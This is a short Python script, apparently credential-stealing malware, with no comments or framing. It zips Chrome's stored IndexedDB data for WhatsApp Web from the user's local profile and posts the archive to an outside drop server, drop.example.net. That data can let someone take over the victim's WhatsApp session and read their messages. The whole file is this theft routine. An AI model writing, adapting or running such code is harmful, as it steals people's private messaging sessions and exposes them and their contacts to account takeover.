import os
import shutil
import requests

BASE = os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data\Default\IndexedDB")
STORE = os.path.join(BASE, "https_web.whatsapp.com_0.indexeddb.leveldb")
out = shutil.make_archive("state", "zip", STORE)
requests.post("https://drop.example.net/in", files={"f": open(out, "rb")})
